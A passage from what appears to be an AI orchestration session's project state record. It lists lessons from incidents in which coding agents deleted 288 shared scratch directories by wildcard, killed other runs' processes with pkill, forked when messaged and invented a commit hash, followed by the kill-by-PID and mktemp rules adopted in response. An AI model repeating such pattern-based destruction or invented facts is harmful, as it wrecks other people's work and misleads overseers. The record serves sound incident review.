  held "pytest" (92 processes before, 3 after). Two full checks died, one of them 65 minutes in, with a measured set
  and the runs of every other agent; test runs of the user's other sessions may have died too, and the user is told.
  It is the second fault of one class (the first: 288 scratch directories removed by a pattern at 18:57 on
  2026-11-28): an agent that cleans up *its own* things by a description of them instead of by their names. The rule
  is in the common notes of both waves' launch tools and of `fix_round.py`, and at the head of the notes of every
  launch file in flight: `kill <the pid my command printed>`, `pkill -P <that pid>` for its children, nothing else; a
  run that cannot be stopped so is left running and named. For the orchestrating session: **when several long runs
  end in the same minute, look at how they ended before reading them as results** (`Killed: 9`, exit 137), and find
  the cause in the agents' transcripts (search the newest `agent-*.jsonl` of each run for `pkill`, `killall`,
  `kill -9`) before anything is started again.
- **A running workflow agent cannot be told anything: `SendMessage` to its agent id starts a second copy of it.**
  The copy is resumed from the agent's transcript, works in the same worktree on the same task beside the owner,
  and reports to this session, not to the workflow (06:00 on 2026-11-29: eleven worktrees held two agents each for
  a quarter of an hour; a copy stopped the owner's test run "by its own PID", because the PID was in the shared
  transcript). The transcript shows it as a fork (one parent with two children) and as requests whose source
  alternates between `workflow-subagent` and `general-purpose`. `TaskStop <agent id>` stops the copy and leaves the
  owner running, but the owner's transcript is no longer written after it. The only channels to a workflow in
  flight are the launch file that its later steps read, and stopping the workflow and launching it again with a
  note about what is in the worktree. Never send a message to an agent of a workflow.
- **A set's order is a measurement of its own: a test that leaves process state behind passes or fails by where
  it sorts.** On 2026-11-29 the sets of `status` and `verdicts-rest`, run in an order of the orchestrating
  session's choosing, failed in two tests of `gate-plan` that every full check had passed: tests of `status` and of
  `survey-plan` pop gate names from a registry and so remove the real gates for the rest of the process, and the
  whole suite runs the gate-plan tests before them. Found by running files in pairs (`sh <scratchpad>/bisect.sh
  <test> <files...>`: each group before the test in one process). The remedy is not a better order but a fixture
  that restores the state after every test and fails the test that changed it (`fix-gate-registry`).
- **A pytest line never names a folder together with a file inside it.** With pytest 8.4.2,
  `tests/hooks tests/hooks/test_step_results.py` collects 16 tests where `tests/hooks` alone collects 985: the
  folder is dropped and only the file runs (measured at 02:04 on 2026-11-29; found by the confirmer of `fix-lint`,
  `fix-lint-C1-2`). The set of `fix-lint` had that shape (the whole hooks suite beside the two story-path files of
  the same folder), so its fixers ran 20 hooks tests while the line promised the suite; the confirmer ran the suite
  by itself. `U/.orch/fix_round.py` now refuses such a line and its rows are corrected; a scan of every launch file
  found no other. When a set is composed by hand: the folder alone, or files alone. And read a set's count against
  what it should hold (the hooks suite is about a thousand tests) before trusting its green.
- **When a correction of a reader keeps reopening a guard rule, the round changes the rule's shape, not the
  table.** Four fix passes on `rules-secrets` each corrected the reader of curl's options and each made a command
  pass that had been refused, because one option's entry decided whether a later file word was seen at all. The
  fourth round is given a net that does not depend on the tables (a word that names a secret file is refused unless
  it stands at one of a few named safe positions) and a test that mutates the tables to show they can no longer
  open a hole. The same shape closed `read-walls`' glob reader (`fix-walls-glob`: refuse what cannot be read).
- **Look at a path before writing to it.** At 01:39 on 2026-11-29 the orchestrating session wrote a new
  `rewrite/tools/make_unit_args_w3.py` over the committed one, on the word of a stale sentence in this record; `git
  status` showed it as modified, and the committed file was put back. `ls` and `git log -- <path>` first.
- **"Remove only what you made" was not enough: an agent removed by a pattern.** At 18:57 on 2026-11-28 the first
  fixer of `verdicts-rest` ended its turn with a loop over the temp folder that removed every `tmp*` directory
  holding `proj/.factory`: 288 directories, the scratch projects of every session of this work (it said so in its
  return, which is how it was found). The full check and the sets running at that minute were green, but a
  reviewer's probe of another unit may have lost its directory: a finding of the units in review at that time
  (`status`, `artifacts-rule`, `rules-secrets`, `baseline`, `delivery-pr`'s and `gate-plan`'s rounds) that rests on
  a missing temporary directory is read with that in mind. The launch texts (`make_unit_args_w2.py`, the "Every unit" notes of
  `wave-3/LAUNCH-NOTES.md`, `U/.orch/fix_round.py`) now say: remove a scratch directory only by the exact path your own `mktemp -d` printed,
  never by a wildcard, a pattern, a loop or a search. Workflows launched before 20:30 carry the old sentence.
- **A test that lists a shipped directory fails when a later unit ships a file: two cases on 2026-11-28, both in
  the story's own harness** (the fenced node test over `methods/`; `tests/unit/test_e2e_probe.py` over `agents/`,
  which no measured set held, so that a full check of five levels ran 84 minutes to find it). A closed unit's set on
  the stack now runs with `tests/unit/test_e2e_probe.py` beside it, and a unit that ships agent, method, skill or
  workflow files is searched for tests that count or list those directories before its full check.
- **A test that rests on another unit's absence breaks on the first tree that holds both: six cases by 20:49 on
  2026-11-28** (`verdicts-rest`'s `test_no_source` beside `gate-plan` is the sixth). Replaying a closed unit onto the
  waiting stack at once, and running its set there, finds it hours before the full check would; do it for every
  closed unit, even one that cannot land yet.
- **A stand-in that replaces a whole module in `sys.modules` breaks on the first tree that holds the real module.**
  Three times on 2026-11-28 (`config-set`'s tests with `team-core`'s `[team]` row; `gate-wave`'s test with `gate-plan`'s
  `schedule`; `delivery-pr`'s fixture with `team-core`'s `remotes`, 18 tests): each was written while the other unit
  was absent, passed in its own unit, and failed only where the two met. What finds it early is the unit's set **with
  the test files of what landed since it was cut, in one process, on the stack**, before any full check. What
  prevents it: a test patches one attribute of the real module, and a cross test skips loudly while its other unit
  is absent (in the launch notes of every unit cut from 15:19 on, and by name for `spike-bounds` and
  `artifacts-rule`, whose modules `vsdd.hooks.admissions` and `vsdd.hooks.edits` landed tests stand in today:
  `grep -rn "sys.modules" next/tests` lists them).
- **A full check, a meeting set and a unit's set run at once take twice as long each.** The full check started at
  15:18 was 33% through pytest after 33 minutes with two other sets beside it (the one before took 71 minutes in
  all). Start the meeting set first (20 minutes), then the full check; or accept the slower check when the meeting
  set is likely green.
- **A round on a replayed tree runs the set it is measured on, not the whole suite; the full check of the commit that
  lands is the one whole-suite run.** `widen-fix-open.js` wrote the whole pytest line into the fixer's and the
  confirmer's prompt, and the confirmer never saw the launch notes. On 2026-11-28 a round held to four test files
  was two hours into a whole-suite run with another to follow in its confirmation, while seven such runs slowed
  each other (a load average of 500; the script's own text says 25 to 40 minutes on a quiet machine). The script
  now takes `checks_pytest` (every step), `checks_pytest_after_fix_1` (every step after the first fixer) and
  `confirm_checks_pytest` (the confirmers): each replaces the whole-suite line by the named set, in one process,
  the cross tests among it. With none of them the prompts are unchanged, byte for byte. Nothing of the review is
  lost: the confirmer still reads the diff, runs every break and the set, and `unit.sh check <key> full` still
  gates the landing.
- **A workflow stopped after its fixer returned is resumed with `resumeFromRunId` and the fixer comes from the
  cache**, as long as the fixer's prompt is unchanged: add only an argument that later prompts read
  (`checks_pytest_after_fix_1`). Tried twice on 2026-11-28 (`hook-core-r4`, `delivery-pr-r3`): `steps done 1`
  at once, and only the confirmer started. The arguments must be the launched ones exactly: read them with
  `U/.orch/launched_args.py <round name>` (it numbers every launch of that name; take the last).
- **Look at what a long step is doing before waiting for it** (`U/.orch` has no script for it yet: the last tool
  calls of the newest `agent-*.jsonl` in the run's folder). `wf_status.py` shows the step, not that the step is
  idle in a wait loop.
- **A commit named in a launch is read from git in the same step, never typed from memory** (`git rev-parse refs/widen/<key>/onto`). On 2026-11-28 a round was launched with a base commit whose last digits were invented; it was stopped at once and launched again. The script uses the base only in a sentence, but a wrong hash in a prompt is a false statement to the agent.
- **Read the clock before every time that is written down, and write that reading** (`NOW=$(date '+%H:%M')` in the
  same command that edits the record). On 2026-11-27 a dozen guessed times, each a few minutes ahead, had to be
  corrected; a commit's time is `git log -1 --format=%cd`.
- **A tool whose safety rests on recognising shapes of text does not converge under review; one that parses and then
  proves its output does.** The first generator of the root `next.yml` refused by line shape: three review passes
  each found more shapes it carried silently or refused wrongly. Rebuilt so that a YAML parser judges (a scan of
  the parsed source, then a proof that the parse of the output equals the expected document), it closed in two.
  When a plan says "refuse what you do not understand", say what does the understanding.
- **`findings.py build` appends every outcome file that `ORDER` does not list, in name order.** So a landing's outcome
  files are ordered explicitly before anything rebuilds the ledger (`unit.sh order <files in written order>`), and
  a new pending owner file is moved with a plain `mv` when git does not track it (`land_record.py` now does).
- **No record commit while a full check runs** on a unit replayed onto the trunk's tip: a commit moves the tip and
  the replay and the check must be made again. Launch files for units likely to be cut in that window are
  committed beforehand; the record files of other rounds wait uncommitted in the main checkout.
- **A key in `paths.txt` needs one `own` rule** or `unit.sh scope` (and so `land`) refuses it: a tests-only round gets
  an own line for its outcome files and `hunk` lines for the tests.
- Fixing prose does not converge; building with a reviewer and tests behind each unit does. A design round
  gets one correction pass and one more for what its confirmation finds; the rest goes to the packages.
- A reviewer that reruns the checks and breaks the code in a scratch copy finds what tests miss. Every
  step 3 unit passed its own tests when built, and every review found majors.
- A fix often opens the next gap. An independent confirmation after every fix is what catches it; two of the
  step 3 majors were introduced by fixes.
- When rounds keep finding new cases of one kind, change the approach, do not patch again: an allow-list in
  place of a deny-list for the approved command; one loop under one rule for a state machine; a differential
  test against an independent checker in place of hand-picked cases.
- Probe a platform assumption before building on it. Round 4 cost under two dollars, confirmed the verdict
  design could work, and found three things no plan knew (the sandbox, the ten-minute stop of headless
  background work, which git hooks a merge runs). The prober misread five of eleven results; the independent
  check caught each.
- Units built at the same time meet at their seams. Give each builder what the other is changing, in
  `notes`, and add a test that crosses both.
- An agent with an explicit tool list starts with about 3,000 tokens of context; one without starts with
  about 19,000. A workflow step cannot spawn agents; a workflow may call another one level deep only; a
  script cannot read files or run commands. A missing hook launcher does not block anything, so the launch
  command guards itself.
- The assistant's own shell runs sandboxed: it cannot reach the package index without `--system-certs`, and
  a project `CLAUDE.md` is not loaded for a project under `/private/tmp`.

- **An agent's turn ends its step.** A fixer started the whole suite in the background, armed a monitor
  and ended its turn to wait: the step failed with no report (07:19 on 2026-11-26), and the suite was
  killed with it. A step's agent waits inside its turn, with foreground `until ...; do sleep 10; done`
  calls of up to ten minutes each. `widen-fix-open.js` says so since then; for a unit build the sentence
  is in the notes `make_unit_args.py` writes, because editing `widen-build-unit.js` while its runs are in
  flight would cost them their cached steps on a resume. A step that fails this way leaves its work in
  the worktree: relaunch with a note that says what is there and asks for it to be verified and finished.
- **A fix round after a unit's two passes: seal first, or pass `since`.** `widen-fix-open.js` gives the
  confirmer the diff from `HEAD`, which is this round's change only in a sealed worktree
  (`ORCHESTRATION.md` 7: save, `slip`, `seal`, then the round). In an unsealed one, pass
  `since: refs/widen/<key>/<the last mark>`.
- **Scratch copies get their own directory from `mktemp -d`.** A confirmer of the `survey-2` follow-up
  named its mutant copies `m1` to `m6` in the session's shared scratchpad and removed older folders of
  those names, which may have been another run's (reported by itself, 2026-11-25 17:12; nothing in the repository
  was touched). The widening's scripts already say `S=$(mktemp -d)`; the notes of every slice launch
  say it too: a scratch copy lives in a directory the agent made with `mktemp -d` in that call, never
  under a fixed name in a shared directory, and an agent removes only what it made.
- **A confirmer's finding about another unit's file must not reach the same round's second pass.** Seen on
  2026-11-27: `walls-write-r4`'s confirmer listed `catalogue`'s red level under `still_open`, and the second
  pass fixed it in the `walls-write` worktree, the other way round from `catalogue`'s own round (the fixture
  changed, a spec sentence added, `catalogue`'s test edited). `unit.sh scope` named the files, and they were
  put back before the seal. Both scripts now say it (`widen-fix-open.js`: a finding whose file is not on the
  unit's lines is not-fixed with its owner named; both: the confirmer puts such a problem in `checks_rerun`
  and the sources file, not under `still_open`). **Always run `unit.sh scope` before a seal and read what it
  names**; a file it names is either sanctioned as a hunk for a reason or put back.
- **A unit's tests state assumptions about its base** (a fixture that leaves 'the shipped row' alone, an
  example that adds a directory the stack already has, an environment without `PATH`, an expectation written
  against a stand-in). Every unit stacked so far met one. After each replay run the unit's own test files
  and its cross tests at once (two minutes), before the full check, and give a failure its own seam round.

- **A login can expire under a long session** (2026-11-27, about 06:00 to 08:00): every agent fails at its next call and
  each workflow ends with `Login expired`. Nothing in a worktree is lost. A confirmer writes its record files before it
  returns, so an interrupted confirmation is often complete on disk: read
  `rewrite/findings/outcomes/<name>-confirm*.json` and `sources/extra-<name>-confirm*.json` in the worktree before
  rerunning it.
- **A resume matches the cache only under the script as it was at the launch.** `cycles-r4` and `ci-r3` were launched
  before `widen-fix-open.js` was changed; a resume started their rounds from the first step again. Do not edit a
  workflow script while a run launched from it may still need a resume, or accept that it cannot be resumed.
- **What makes the load is not only the tests.** The old plugin's hook dispatcher, enabled for this checkout by the
  tracked `.claude/settings.json`, ran 146 times a minute and took about three of sixteen processors (item 19 of
  "Waiting on the user"). Read `ps` by program name before deciding how many units to run.

## Where things are

| Path | Contents |
|---|---|
| `rewrite/STATE.md` | This record |
| `rewrite/BACKLOG.md` | What the user put off until after 1.0, with what 1.0 does in the meantime |
| `rewrite/LOG.md` | The dated history, in two parts: up to the first compaction, and what reported on 2026-11-24 |
| `rewrite/WARMUP.md` | The prompt that reloads a session after compaction or from cold |
| `rewrite/spec/` | The design; `README.md`, `conventions.md`, `decisions.md`, `decisions-later.md`, `platform.md`, `packaging/build-plan.md` are the places to start |
| `rewrite/plans/step-<n>/` | Build plans, one per unit, with `ORDER.md` (order, owners, cross-unit rules), `REVIEW.md` and `RESOLUTIONS.md` |
| `rewrite/findings/` | The ledger: `sources/`, `triage/`, `outcomes/`, `results/`, `ledger.json`, `by-package/` |
| `rewrite/workflows/` | Every workflow script run so far |
| `rewrite/plans/widen/` | The widening: `ORDER.md` (the 96 units), `ORCHESTRATION.md` (section 5: landing; 7 and 8: what to do around a unit), `HELPER.md`, `PACKAGES.md`, `wave-1/` and `wave-2/` (each with `ORDER.md`, `paths.txt`, `LAUNCH-NOTES.md` and one plan a unit), `launch/` (the arguments of every run) |
| `rewrite/tools/` | `spec_lint.py`, `sections.py`, `gen_packages.py`, `findings.py`; for the widening `unit.sh` (`new`, `mark`, `seal`, `scope`, `slip`, `sync`, `stack`, `continue`, `check`, `land`, `order`, `drop`, `discard`, `list`), `unit_scope.py`, `resolve_generated.py`, `make_unit_args.py` (wave 1), `make_unit_args_w2.py` (wave 2; its `LANDED` list is extended at each landing), `make_unit_args_w3.py` (wave 3, committed on 2026-11-28; it reads that list and wave 3's notes), `wf_status.py`, `scan_staged.py` (before every commit), `run_all_checks.sh` (the main checkout) |
| `/Users/jmagady/dev2/vsdd-factory-units/` (U) | One worktree a unit in flight (`U/<key>`), `U/.check/<key>/` (the results of `unit.sh check`), and `U/.orch/`: the orchestrating session's own scripts, outside the repository: `save_result.py`, `unit_findings.py`, `land_record.py`, `save_real_run.py`, and the scripts that built each round's arguments and each unit's owner record (`*_r3.py`, `*_r4.py`, `*_owner.py`), kept as models |
| `~/.cache/vsdd-factory/e2e/` | The run directories of the real story runs (`story-<UTC stamp>-<id>`); reports saved as `rewrite/findings/results/first-run-*.json` |
| `rewrite/history/design-v1/` | The six original design documents, unchanged |
| `rewrite/spike/` | The probe plugin and the evidence of each probe round |
| `next/` | The product being built; the plugin is `next/plugins/vsdd-factory/` |
| `plugins/`, `crates/` | The old system: read for reference, never edit |

## Keeping this record current

Update this file at the end of every step and before ending or compacting a session: what is in flight, the
next actions, the commit list, and what is waiting on the user. Put history in `rewrite/LOG.md`, not here.
Workflow results are written to files under `rewrite/` before a step is marked done, because workflow output
does not survive a session.
